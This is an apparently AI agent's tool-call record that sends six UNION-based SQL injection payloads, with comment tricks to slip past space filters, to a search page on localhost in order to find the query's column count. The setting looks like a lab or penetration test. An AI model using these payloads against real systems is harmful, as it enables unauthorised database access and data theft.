# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["admin'/**/union/**/select/**/1#","admin'/**/union/**/select/**/1,2#","admin'/**/union/**/select/**/1,2,3#","admin'/**/union/**/select/**/1,2,3,4#","admin'/**/union/**/select/**/1,2,3,4,5#","admin'/**/union/**/select/**/1,2,3,4,5,6#"]}},"identifier":"union_hash_cols"}
```

